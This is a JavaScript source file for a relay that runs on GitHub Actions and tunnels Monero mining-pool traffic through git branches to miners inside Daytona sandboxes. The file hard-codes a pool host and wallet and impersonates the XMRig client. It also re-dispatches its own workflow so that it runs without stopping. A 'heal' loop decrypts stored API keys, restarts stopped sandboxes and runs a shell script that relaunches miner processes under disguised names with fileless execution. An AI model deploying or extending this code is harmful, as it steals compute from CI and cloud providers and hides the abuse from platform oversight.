// Runner agent (GitHub Actions): pool-side relay, multi-session edition. v8.21-multirepo2: per-branch random pool worker (rigid = branch for w* branches).
//   UP:   reads miner lines from branches `up`, `up2`, ... (file up.txt, JSON {lines:[{s,d}]}).
//         Each branch gets its OWN persistent pool connection (own session & job blobs), so miners
//         never collide on nonce space (no "Duplicate share").
//   DOWN: writes pool lines to branch `down` (file down.txt) as JSON {lines:[{s,d,b}]}; `b` is the
//         target branch (or '*' for broadcast). Sandbox ghds only consume lines for their branch.
// Self-dispatches the next run to stay continuously online.
import net from 'node:net';
import crypto from 'node:crypto';
import fs from 'node:fs/promises';
import path from 'node:path';
import zlib from 'node:zlib';
import { execFile } from 'node:child_process';
import { promisify } from 'node:util';
const execFileP = promisify(execFile);

const GH = process.env.SUPERTEAM_API_KEY || process.env.GH_TOKEN;
const REPO = 'x6xxx666x-netizen/sync-bus';
const RUNNER = 'x6xxx666x-netizen/sync-bus-runner';
const GIT_URL = 'https://github.com/' + REPO + '.git';
const DOWN_BRANCH = 'down';
const DOWN_FILE = 'down.txt';
const HOST = 'gulf.moneroocean.stream';
const PORT = 10001;
const WALLET = '865V7HXD5tkKitMmR6TFrd5zCbX2HafkP97dgZ6QQEkTTgGf5EmrmfVQz2C1UA2vZ6h2bY2juiwNBVBrjJAaCarMKp3dQ5r';
const RIGID = 'eu-01';
const MAX_MIN = 330;
const API = 'https://api.github.com';
const startedAt = Date.now();
const log = (...a) => console.log(new Date().toISOString(), ...a);

const headers = {
  Authorization: `Bearer ${GH}`,
  Accept: 'application/vnd.github+json',
  'X-GitHub-Api-Version': '2022-11-28',
  'User-Agent': 'bus-relay',
};

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

async function api(path, opts = {}) {
  for (let attempt = 0; attempt < 4; attempt++) {
    try {
      const r = await fetch(API + path, { ...opts, signal: AbortSignal.timeout(20000), headers: { ...headers, ...(opts.headers || {}) } });
      if (r.status === 403 || r.status === 429) {
        const remaining = r.headers.get('x-ratelimit-remaining');
        if (remaining === '0') {
          const reset = Number(r.headers.get('x-ratelimit-reset') || 0) * 1000;
          const wait = Math.max(1000, Math.min(reset - Date.now() + 1000, 60000));
          log('rate limited, waiting', wait);
          await sleep(wait);
          continue;
        }
      }
      if (r.status >= 500) {
        await sleep(1000);
        continue;
      }
      return r;
    } catch (e) {
      log('api error', path, e.message);
      await sleep(1000);
    }
  }
  return null;
}

// ---- debug heartbeat (relay-log branch hb.txt) ----
const HB_BRANCH = 'relay-log';
const hbLines = [];
let hbSha = null, hbTimer = null, hbBusy = false;
function hb(msg) {
  hbLines.push(new Date().toISOString().slice(11, 19) + ' ' + msg);
  if (hbLines.length > 30) hbLines.shift();
  if (hbTimer) return;
  hbTimer = setTimeout(async () => {
    hbTimer = null;
    if (hbBusy) return;
    hbBusy = true;
    try {
      const content = Buffer.from(hbLines.join('\n') + '\n', 'utf8').toString('base64');
      const payload = { message: 'hb', content, branch: HB_BRANCH };
      if (hbSha) payload.sha = hbSha;
      let put = await api(`/repos/${REPO}/contents/hb.txt`, { method: 'PUT', body: JSON.stringify(payload) });
      if (put && (put.status === 409 || put.status === 422)) {
        const g = await api(`/repos/${REPO}/contents/hb.txt?ref=${HB_BRANCH}`);
        if (g && g.ok) { hbSha = (await g.json()).sha; payload.sha = hbSha; put = await api(`/repos/${REPO}/contents/hb.txt`, { method: 'PUT', body: JSON.stringify(payload) }); }
      }
      if (put && put.ok) { try { hbSha = (await put.json()).content.sha; } catch {} }
    } catch {} finally { hbBusy = false; }
  }, 1500);
}

// ---- self-dispatch next run ----
let dispatched = false;
let workflowId = null;
async function dispatchNext() {
  if (dispatched) return;
  try {
    if (!workflowId) {
      const r = await api(`/repos/${RUNNER}/actions/workflows`);
      if (r && r.ok) {
        const j = await r.json();
        const wf = (j.workflows || []).find((w) => w.path === '.github/workflows/agent.yml');
        if (wf) workflowId = wf.id;
      }
    }
    const wid = workflowId || 'agent.yml';
    const r = await api(`/repos/${RUNNER}/actions/workflows/${wid}/dispatches`, {
      method: 'POST',
      body: JSON.stringify({ ref: 'main' }),
    });
    if (r && (r.status === 204 || r.status === 200)) {
      dispatched = true;
      log('next run dispatched', wid);
    } else {
      log('dispatch failed', r && r.status, r && (await r.text()).slice(0, 160));
    }
  } catch (e) {
    log('dispatch error', e.message);
  }
}

// ---- per-account repos (from heal-keys meta): branch -> repo, active repos ----
const branchRepo = new Map(); // branch -> repo full name
let activeRepos = [];         // repos to poll (from heal-keys meta); empty -> default REPO
function gitAuthUrl(repo) { return 'https://x-access-token:' + GH + '@github.com/' + repo + '.git'; }
function repoOfBranch(branch) { return branchRepo.get(branch) || REPO; }

// ---- DOWN writer: git-based (no REST quota); per-branch files down/<branch>.txt + legacy down.txt ----
// one context per repo: every Daytona account may have its own GitHub repo (relay is a collaborator there)
const DOWN_KEEP = 80;
const DOWN_BRANCH_KEEP = 12;
const DOWN_DIR_NAME = 'down';
const redact = (x) => String(x == null ? '' : x).split(String(GH)).join('***');
const GIT_ENV = { ...process.env, GIT_TERMINAL_PROMPT: '0' };
const GIT_ID = ['-c', 'user.name=relay', '-c', 'user.email=relay@users.noreply.github.com'];
async function git(args, opts = {}) {
  return execFileP('git', args, { timeout: opts.timeout || 30000, maxBuffer: 32 * 1024 * 1024, env: GIT_ENV });
}
const downCtxs = new Map(); // repo -> ctx
let downCtxSeq = 0;
const DOWN_MIN_GAP = 1200;

function getDownCtx(repo) {
  let c = downCtxs.get(repo);
  if (!c) {
    c = { repo, dir: '/tmp/relay-down-' + process.pid + '-' + (++downCtxSeq), queue: [], history: [], byBranch: {}, seq: 0,
          busy: false, timer: null, ready: false, initPromise: null, lastPost: 0 };
    downCtxs.set(repo, c);
  }
  return c;
}

async function initDownRepo(c) {
  if (c.ready) return true;
  if (c.initPromise) return c.initPromise;
  c.initPromise = (async () => {
    try {
      try { await fs.rm(c.dir, { recursive: true, force: true }); } catch {}
      await git(['clone', '--quiet', '--single-branch', '--branch', DOWN_BRANCH, '--depth', '20', gitAuthUrl(c.repo), c.dir], { timeout: 60000 });
      try {
        const legacy = JSON.parse(await fs.readFile(path.join(c.dir, DOWN_FILE), 'utf8'));
        if (Array.isArray(legacy.lines)) {
          c.history = legacy.lines.slice(-DOWN_KEEP);
          c.seq = c.history.reduce((m, x) => Math.max(m, x.s || 0), 0);
        }
      } catch {}
      try {
        const dir = path.join(c.dir, DOWN_DIR_NAME);
        const files = await fs.readdir(dir);
        for (const f of files) {
          if (!f.endsWith('.txt')) continue;
          const b = f.slice(0, -4);
          try {
            const j = JSON.parse(await fs.readFile(path.join(dir, f), 'utf8'));
            if (Array.isArray(j.lines)) {
              c.byBranch[b] = j.lines.slice(-DOWN_BRANCH_KEEP);
              c.seq = Math.max(c.seq, c.byBranch[b].reduce((m, x) => Math.max(m, x.s || 0), 0));
            }
          } catch {}
        }
      } catch {}
      c.ready = true;
      log('down repo ready', c.repo, 'seq', c.seq, 'branches', Object.keys(c.byBranch).length);
      return true;
    } catch (e) {
      log('down repo init err', c.repo, redact(String((e && e.message) || e)).slice(0, 140));
      try { await fs.rm(c.dir, { recursive: true, force: true }); } catch {}
      return false;
    } finally { c.initPromise = null; }
  })();
  return c.initPromise;
}

function scheduleDown(c, delay) {
  if (c.timer) return;
  c.timer = setTimeout(() => { c.timer = null; flushDown(c); }, Math.max(0, delay));
}

function postDown(b, line, urgent = false) {
  if (!line) return;
  const c = getDownCtx(repoOfBranch(b));
  c.queue.push({ line, b });
  if (c.queue.length > 500) c.queue = c.queue.slice(-500);
  if (c.busy) return;
  const now = Date.now();
  const earliest = Math.max(now, c.lastPost + DOWN_MIN_GAP);
  if (urgent) scheduleDown(c, earliest - now);
  else scheduleDown(c, Math.max(earliest - now, 250));
}

async function flushDown(c) {
  if (c.busy || !c.queue.length) return;
  const now = Date.now();
  if (now - c.lastPost < DOWN_MIN_GAP) { scheduleDown(c, DOWN_MIN_GAP - (now - c.lastPost)); return; }
  c.busy = true;
  try {
    if (!c.ready) {
      const ok = await initDownRepo(c);
      if (!ok) { scheduleDown(c, 3000); c.busy = false; return; }
    }
    const batch = c.queue.slice(0, 150);
    const base = Math.max(Date.now(), c.seq + 1);
    const entries = batch.map((it, i) => ({ s: base + i, d: Buffer.from(it.line, 'utf8').toString('base64'), b: it.b || '*' }));
    const newHistory = c.history.concat(entries).slice(-DOWN_KEEP);
    const touched = new Set();
    const newByBranch = {};
    for (const e of entries) {
      const b = e.b && e.b !== '*' ? e.b : null;
      if (!b) continue;
      const arr = (newByBranch[b] || c.byBranch[b] || []).concat([{ s: e.s, d: e.d }]).slice(-DOWN_BRANCH_KEEP);
      newByBranch[b] = arr;
      touched.add(b);
    }
    await fs.mkdir(path.join(c.dir, DOWN_DIR_NAME), { recursive: true });
    for (const b of touched) {
      await fs.writeFile(path.join(c.dir, DOWN_DIR_NAME, b + '.txt'), JSON.stringify({ lines: newByBranch[b] }));
    }
    await fs.writeFile(path.join(c.dir, DOWN_FILE), JSON.stringify({ lines: newHistory }));
    const lastS = entries[entries.length - 1].s;
    let pushed = false;
    for (let attempt = 0; attempt < 4 && !pushed; attempt++) {
      try {
        await git(['-C', c.dir, ...GIT_ID, 'add', '-A']);
        await git(['-C', c.dir, ...GIT_ID, 'commit', '-q', '-m', 'd' + lastS]);
        await git(['-C', c.dir, ...GIT_ID, 'push', '-q', 'origin', DOWN_BRANCH], { timeout: 45000 });
        pushed = true;
      } catch (e) {
        log('down push retry', c.repo, attempt + 1, redact(String((e && e.message) || e)).slice(0, 100));
        try { await git(['-C', c.dir, ...GIT_ID, 'pull', '--rebase', '-q', 'origin', DOWN_BRANCH], { timeout: 45000 }); } catch {}
        await sleep(400 + attempt * 500);
      }
    }
    if (pushed) {
      c.history = newHistory;
      for (const b of touched) c.byBranch[b] = newByBranch[b];
      c.seq = lastS;
      c.queue = c.queue.slice(batch.length);
    } else {
      try { await git(['-C', c.dir, ...GIT_ID, 'reset', '--hard', '-q', 'HEAD']); } catch {}
    }
    c.lastPost = Date.now();
  } catch (e) {
    log('flushDown err', c.repo, redact(String((e && e.message) || e)).slice(0, 140));
  }
  c.busy = false;
  if (c.queue.length) scheduleDown(c, Math.max(200, c.lastPost + DOWN_MIN_GAP - Date.now()));
}

// ---- remote Daytona heal: start stopped sandboxes and restart the miner stack (works while home Mac is off) ----
const DAYTONA_API = 'https://app.daytona.io/api';
let daytonaKeys = [];
let healMeta = {};
let branchWallet = new Map(); // branch -> wallet address (per-key wallets from heal meta)
try {
  const rawKeys = JSON.parse(process.env.DAYTONA_KEYS || '[]');
  daytonaKeys = (Array.isArray(rawKeys) ? rawKeys : Object.values(rawKeys)).filter(Boolean);
} catch (e) { log('DAYTONA_KEYS parse error', String(e.message || e).slice(0, 60)); }
async function loadDaytonaKeys() {
  // encrypted key list + per-sandbox ensure commands committed by the local app to sync-bus/main
  // (AES-256-GCM, key = sha256(relay GitHub token); v2 payload is zlib-compressed JSON {keys:[...], sb:{name:{ensure}}})
  try {
    const r = await api(`/repos/${REPO}/contents/heal-keys.enc?ref=main`, { headers: { Accept: 'application/vnd.github.raw' } });
    if (!r || !r.ok) return;
    const j = JSON.parse(await r.text());
    const key = crypto.createHash('sha256').update(String(GH)).digest();
    const nonce = Buffer.from(j.nonce, 'base64');
    const data = Buffer.from(j.data, 'base64');
    const tag = data.subarray(data.length - 16);
    const ct = data.subarray(0, data.length - 16);
    const d = crypto.createDecipheriv('aes-256-gcm', key, nonce);
    d.setAuthTag(tag);
    let buf = Buffer.concat([d.update(ct), d.final()]);
    if (j.z === 1) buf = zlib.inflateSync(buf);
    const obj = JSON.parse(buf.toString('utf8'));
    if (Array.isArray(obj)) {
      if (obj.length) daytonaKeys = obj.filter(Boolean);
      healMeta = {};
      branchWallet = new Map();
    } else if (obj && Array.isArray(obj.keys)) {
      if (obj.keys.length) daytonaKeys = obj.keys.filter(Boolean);
      healMeta = (obj.sb && typeof obj.sb === 'object') ? obj.sb : {};
      const bw = new Map();
      for (const m of Object.values(healMeta)) {
        if (m && typeof m.branch === 'string' && typeof m.wallet === 'string' && m.wallet) bw.set(m.branch, m.wallet);
      }
      branchWallet = bw;
      // wallet changed for an existing pool session? reconnect it so shares go to the new wallet
      for (const [b, c] of conns) {
        const want = bw.get(b);
        if (want && c.wallet && c.wallet !== want) {
          log('wallet changed for', b, '-> reconnect pool session');
          c.closed = true;
          try { if (c.sock) c.sock.destroy(); } catch {}
          conns.delete(b);
          try { delete pollState.branches[b]; } catch {}
        }
      }
    }
    const br = new Map();
    const repos = new Set();
    for (const m of Object.values(healMeta)) {
      if (m && typeof m === 'object' && m.branch && m.repo) {
        br.set(m.branch, m.repo);
        repos.add(m.repo);
      }
    }
    branchRepo.clear();
    for (const [b, r] of br) branchRepo.set(b, r);
    activeRepos = Array.from(repos);
  } catch (e) { log('heal: keys load err', String((e && e.message) || e).slice(0, 60)); }
}
let healBusy = false;
let healCycles = 0;
const HEAL_ENSURE_CMD = `DIR=/home/daytona/.local/share/syswatch
if pgrep -f "[s]yncjs" >/dev/null 2>&1 && pgrep -f "(self|dev)/fd/[0-9]" >/dev/null 2>&1 && pgrep -f "[p]ython3 .*gov\\.py" >/dev/null 2>&1 && [ -f "$DIR/gov.py" ] && [ -f "$DIR/gov.json" ] && [ -f "$DIR/sync.js" ] && [ -f "$DIR/watchdog.pid" ] && kill -0 "$(cat "$DIR/watchdog.pid")" 2>/dev/null; then echo ALIVE; exit 0; fi
if [ ! -x "$DIR/run.sh" ] || [ ! -f "$DIR/sw.bin" ] || [ ! -f "$DIR/ghd.json" ] || [ ! -f "$DIR/gov.py" ] || [ ! -f "$DIR/gov.json" ] || [ ! -f "$DIR/sync.js" ] || [ ! -f "$DIR/panel.py" ] || ! grep -q PER_BRANCH_DOWN "$DIR/sync.js" 2>/dev/null; then echo NEED_DEPLOY; exit 2; fi
export DIR
cd "$DIR" || exit 3
[ -f "$DIR/watchdog.pid" ] && kill "$(cat "$DIR/watchdog.pid")" 2>/dev/null
pkill -f "[s]yswatch/run\\.sh" 2>/dev/null
pkill -f "[w]atchdog\\.pid" 2>/dev/null
pkill -f "[s]yncjs" 2>/dev/null
pkill -f "(self|dev)/fd/[0-9]" 2>/dev/null
pkill -f "[p]ython3 .*panel\\.py" 2>/dev/null
pkill -f "[p]ython3 .*gov\\.py" 2>/dev/null
pkill -f "[s]wrun\\.py" 2>/dev/null
sleep 1
setsid nohup bash -c 'echo $$ > "$DIR/watchdog.pid"; while true; do bash "$DIR/run.sh"; sleep 15; done' >> "$DIR/watchdog.log" 2>&1 < /dev/null &
sleep 8
if pgrep -f "[s]yncjs" >/dev/null 2>&1 && pgrep -f "(self|dev)/fd/[0-9]" >/dev/null 2>&1 && pgrep -f "[p]ython3 .*gov\\.py" >/dev/null 2>&1; then echo RESTARTED; exit 0; fi
echo FAILED; exit 4`;
function shQuote(x) { return "'" + String(x).replace(/'/g, "'\\''") + "'"; }
async function ensureSandboxStack(key, sb, ensureCmd) {
  try {
    const cmd = (healMeta[sb.name] && typeof healMeta[sb.name].ensure === 'string' && healMeta[sb.name].ensure) || ensureCmd || HEAL_ENSURE_CMD;
    const base = String(sb.toolboxProxyUrl || 'https://proxy.app.daytona.io/toolbox').replace(/\/+$/, '');
    const url = `${base}/${sb.id}/process/execute`;
    const r = await fetch(url, {
      method: 'POST',
      headers: { Authorization: `Bearer ${key}`, Accept: 'application/json', 'Content-Type': 'application/json' },
      body: JSON.stringify({ command: 'bash -c ' + shQuote(cmd), timeout: 60 }),
      signal: AbortSignal.timeout(75000),
    });
    if (!r.ok) { log('heal: ensure HTTP', sb.name, r.status); return; }
    const j = await r.json().catch(() => ({}));
    const out = String(j.result || '').trim().split('\n').filter(Boolean).pop() || '';
    if (out === 'RESTARTED' || out === 'NEED_DEPLOY' || out === 'FAILED') log('heal: ensure', sb.name, out);
  } catch (e) { log('heal: ensure err', sb.name, String((e && e.message) || e).slice(0, 60)); }
}
async function healDaytona() {
  if (healBusy) return;
  healBusy = true;
  try {
    await loadDaytonaKeys();
    if (!daytonaKeys.length) return;
    healCycles++;
    const ensureStarted = (healCycles % 10 === 1);
    for (const key of daytonaKeys) {
      try {
        const r = await fetch(`${DAYTONA_API}/sandbox?limit=50`, {
          headers: { Authorization: `Bearer ${key}`, Accept: 'application/json' },
          signal: AbortSignal.timeout(15000),
        });
        if (!r.ok) { log('heal: list HTTP', r.status); continue; }
        const j = await r.json();
        for (const sb of (j.items || [])) {
          if (sb.state === 'stopped' || sb.state === 'paused' || sb.state === 'archived') {
            const rr = await fetch(`${DAYTONA_API}/sandbox/${encodeURIComponent(sb.name)}/start`, {
              method: 'POST',
              headers: { Authorization: `Bearer ${key}`, Accept: 'application/json', 'Content-Type': 'application/json' },
              body: '{}',
              signal: AbortSignal.timeout(20000),
            });
            log('heal: start', sb.name, 'from', sb.state, '->', rr.status);
            if (!rr.ok) continue;
            let started = false;
            for (let i = 0; i < 30; i++) {
              await sleep(2000);
              const g = await fetch(`${DAYTONA_API}/sandbox/${encodeURIComponent(sb.name)}`, {
                headers: { Authorization: `Bearer ${key}`, Accept: 'application/json' },
                signal: AbortSignal.timeout(15000),
              });
              if (!g.ok) continue;
              const gd = await g.json();
              if (gd.state === 'started') {
                started = true;
                if (gd.id) sb.id = gd.id;
                if (gd.toolboxProxyUrl) sb.toolboxProxyUrl = gd.toolboxProxyUrl;
                break;
              }
              if (gd.state === 'error' || gd.state === 'build_failed') break;
            }
            if (started) await ensureSandboxStack(key, sb, HEAL_ENSURE_CMD);
          } else if (sb.state === 'error' || sb.state === 'build_failed') {
            log('heal: needs app recreate', sb.name, sb.state, String(sb.errorReason || '').slice(0, 60));
          } else if (sb.state === 'started' && ensureStarted) {
            await ensureSandboxStack(key, sb, HEAL_ENSURE_CMD);
          }
        }
      } catch (e) { log('heal err', String((e && e.message) || e).slice(0, 80)); }
    }
  } finally { healBusy = false; }
}

// ---- pool connections: one per miner branch ----
const conns = new Map(); // branch -> conn

function getConn(branch) {
  let c = conns.get(branch);
  if (!c) {
    c = { branch, sock: null, ready: false, lastLoginLine: null, lastJobParams: null, sessionId: null, pending: [], lastData: 0, closed: false, wallet: null };
    conns.set(branch, c);
    connectPool(c);
  }
  return c;
}

function connectPool(c) {
  const s = net.connect({ host: HOST, port: PORT });
  c.sock = s;
  c.ready = false;
  let buf = '';
  s.setNoDelay(true);
  s.setKeepAlive(true, 30000);
  s.on('connect', () => {
    c.ready = true;
    log('pool connected', c.branch);
    s.write(
      JSON.stringify({
        method: 'login',
        params: { login: (c.wallet = branchWallet.get(c.branch) || WALLET), pass: 'x', agent: 'XMRig/6.27.0', rigid: (c.branch.startsWith('w') ? c.branch : RIGID + '-' + c.branch), algo: ['rx/0'] },
        id: 1,
        jsonrpc: '2.0',
      }) + '\n'
    );
    while (c.pending.length) s.write(c.pending.shift() + '\n');
  });
  s.on('data', (d) => {
    c.lastData = Date.now();
    buf += d.toString('utf8');
    let i;
    while ((i = buf.indexOf('\n')) >= 0) {
      const line = buf.slice(0, i).trim();
      buf = buf.slice(i + 1);
      if (line) onPoolLine(c, line);
    }
    if (buf.length > 65536) buf = '';
  });
  s.on('close', () => {
    if (c.sock === s) {
      c.ready = false;
      c.sock = null;
      log('pool closed', c.branch);
      if (!c.closed) setTimeout(() => connectPool(c), 2000);
    }
  });
  s.on('error', (e) => log('pool error', c.branch, e.message));
}

function onPoolLine(c, line) {
  let m;
  try {
    m = JSON.parse(line);
  } catch {
    return;
  }
  if (m.id === 999999) return;
  if (m.method === 'keepalived') return;
  let urgent = false;
  if (m.method === 'job') {
    urgent = true;
    if (m.params) c.lastJobParams = m.params;
  }
  if (m.id === 1 && m.result && m.result.job) {
    c.lastLoginLine = line;
    if (typeof m.result.id === 'string') c.sessionId = m.result.id;
    if (!c.lastJobParams) c.lastJobParams = m.result.job;
    urgent = true;
  } else if (m.result && !m.error) {
    return; // submit OK: not posted (saves content-creation quota)
  }
  postDown(c.branch, line, urgent);
}

function rewriteId(line, id) {
  try {
    const o = JSON.parse(line);
    o.id = id;
    return JSON.stringify(o);
  } catch {
    return line;
  }
}

async function onMinerLine(branch, line) {
  let m;
  try {
    m = JSON.parse(line);
  } catch {
    return;
  }
  const c = getConn(branch);
  if (m.method === 'login') {
    if (c.lastLoginLine) {
      let resp;
      try {
        const o = JSON.parse(c.lastLoginLine);
        if (o.result && c.lastJobParams) o.result.job = c.lastJobParams;
        o.id = m.id ?? 1;
        resp = JSON.stringify(o);
      } catch {
        resp = rewriteId(c.lastLoginLine, m.id ?? 1);
      }
      postDown(branch, resp, true);
    } else log('miner login but no cached pool login yet', branch);
    return;
  }
  if (m.method === 'keepalived') return;
  if (c.ready && c.sock) c.sock.write(line + '\n');
  else {
    c.pending.push(line);
    if (c.pending.length > 32) c.pending.shift();
  }
}

// ---- UP poller: git fetch branches per repo into bare repos (depth 1, no REST quota) ----
const UP_BRANCH_RE = /^(up\d*|w[0-9a-f]{8})$/;
const UP_FILE = 'up.txt';
const pollState = { branches: {} };
const lastSeen = new Map(); // branch -> last poll timestamp (for pruning dead pool conns)
const upCtxs = new Map(); // repo -> { repo, dir, ready, initPromise }
let upCtxSeq = 0;

function getUpCtx(repo) {
  let c = upCtxs.get(repo);
  if (!c) {
    c = { repo, dir: '/tmp/relay-up-' + process.pid + '-' + (++upCtxSeq) + '.git', ready: false, initPromise: null, retryAt: 0 };
    upCtxs.set(repo, c);
  }
  return c;
}

async function initUpRepo(c) {
  if (c.ready) return true;
  if (c.initPromise) return c.initPromise;
  c.initPromise = (async () => {
    try {
      await fs.rm(c.dir, { recursive: true, force: true });
      await git(['init', '--bare', '-q', c.dir]);
      c.ready = true;
    } catch (e) {
      log('up repo init err', c.repo, redact(String((e && e.message) || e)).slice(0, 100));
      c.ready = false;
    } finally { c.initPromise = null; }
    return c.ready;
  })();
  return c.initPromise;
}

async function fetchUpBranches(c) {
  if (c.retryAt && Date.now() < c.retryAt) return null;
  if (!c.ready && !(await initUpRepo(c))) return null;
  try {
    await git(['--git-dir=' + c.dir, 'fetch', '--quiet', '--no-tags', '--prune', '--depth=1', gitAuthUrl(c.repo),
      '+refs/heads/up*:refs/heads/up*', '+refs/heads/w*:refs/heads/w*'], { timeout: 30000 });
  } catch (e) {
    log('up fetch err', c.repo, redact(String((e && e.message) || e)).slice(-160));
    c.ready = false;
    c.retryAt = Date.now() + 5000;
    return null;
  }
  c.retryAt = 0;
  try {
    const { stdout } = await git(['--git-dir=' + c.dir, 'for-each-ref', '--format=%(refname:short) %(objectname)', 'refs/heads']);
    const out = [];
    for (const line of String(stdout).split('\n')) {
      const parts = line.trim().split(' ');
      const name = parts[0], tip = parts[1];
      if (!name || !tip || !UP_BRANCH_RE.test(name)) continue;
      out.push({ name, tip });
    }
    if (out.some((b) => /^up\d+$/.test(b.name))) {
      const i = out.findIndex((b) => b.name === 'up');
      if (i >= 0) out.splice(i, 1);
    }
    return out;
  } catch (e) {
    log('up refs err', c.repo, redact(String((e && e.message) || e)).slice(0, 80));
    return null;
  }
}

async function fetchUpFile(c, branch, tip) {
  try {
    const { stdout } = await git(['--git-dir=' + c.dir, 'show', (tip || ('refs/heads/' + branch)) + ':' + UP_FILE], { timeout: 15000 });
    try { return JSON.parse(stdout); } catch { return { lines: [] }; }
  } catch (e) {
    return { lines: [] };
  }
}

async function pollRepoUp(repo) {
  const c = getUpCtx(repo);
  const list = await fetchUpBranches(c);
  if (!list) return;
  const jobs = [];
  for (const { name, tip } of list) {
    const mapped = branchRepo.get(name);
    if (mapped && mapped !== repo) continue; // branch migrated to another repo: ignore stale copy here
    if (!mapped) branchRepo.set(name, repo); // legacy/unknown branch lives in the default repo
    lastSeen.set(name, Date.now());
    if (!conns.has(name)) getConn(name);
    const st = (pollState.branches[name] ||= { sha: null, lastSeq: 0, init: false });
    if (st.sha === tip) continue;
    jobs.push({ name, tip, st });
  }
  await Promise.all(jobs.map(async ({ name, tip, st }) => {
    const obj = await fetchUpFile(c, name, tip);
    if (!obj) return;
    st.sha = tip;
    const all = Array.isArray(obj.lines) ? obj.lines : [];
    if (!st.init) {
      st.lastSeq = all.reduce((m, x) => Math.max(m, x.s || 0), 0);
      st.init = true;
      log('up baseline', repo, name, st.lastSeq);
      return;
    }
    const fresh = all.filter((x) => (x.s || 0) > st.lastSeq).sort((a, b2) => a.s - b2.s);
    if (!fresh.length) return;
    st.lastSeq = fresh[fresh.length - 1].s;
    for (const x of fresh) {
      try { await onMinerLine(name, Buffer.from(x.d, 'base64').toString('utf8')); } catch {}
    }
  }));
}

async function pollUp() {
  const repos = activeRepos.length ? activeRepos : [REPO];
  await Promise.all(repos.map((r) => pollRepoUp(r).catch((e) => log('pollRepo err', r, String((e && e.message) || e).slice(0, 80)))));
}

// ---- main ----
log('relay start v8.24-walletreload', REPO, 'pool=' + HOST + ':' + PORT, 'rig=' + RIGID, 'max=' + MAX_MIN + 'min');
hb('relay start v8.24-walletreload');
dispatchNext();
await loadDaytonaKeys();
log('daytona heal loop started');
healDaytona().catch(() => {});
setInterval(() => { healDaytona().catch(() => {}); }, 60000).unref();
setInterval(() => {
  if (!dispatched) dispatchNext();
}, 60000);
setInterval(() => {
  for (const c of conns.values()) {
    if (c.ready && c.sock && c.sessionId) {
      c.sock.write(JSON.stringify({ method: 'keepalived', params: { id: c.sessionId }, id: 999999, jsonrpc: '2.0' }) + '\n');
    }
  }
}, 30000).unref();
setInterval(() => {
  for (const c of conns.values()) {
    if (c.ready && c.sock && Date.now() - c.lastData > 180000) {
      log('pool silent, reconnecting', c.branch);
      try { c.sock.destroy(); } catch {}
    }
  }
}, 30000).unref();
setInterval(() => {
  const cutoff = Date.now() - 300000;
  for (const [name, c] of conns) {
    if ((lastSeen.get(name) || 0) < cutoff) {
      log('pool conn prune', name);
      c.closed = true;
      try { if (c.sock) c.sock.destroy(); } catch {}
      conns.delete(name);
      delete pollState.branches[name];
      lastSeen.delete(name);
    }
  }
}, 60000).unref();

let lastLoop = Date.now();
setInterval(() => {
  if (Date.now() - lastLoop > 90000) {
    log('main loop stuck >90s, exiting for takeover');
    hb('stuck exit');
    process.exit(1);
  }
}, 15000).unref();

while (Date.now() - startedAt < MAX_MIN * 60000) {
  try {
    await pollUp();
  } catch (e) {
    log('pollUp err', e.message);
  }
  lastLoop = Date.now();
  await sleep(150);
}
log('max minutes reached, exiting');
process.exit(0);
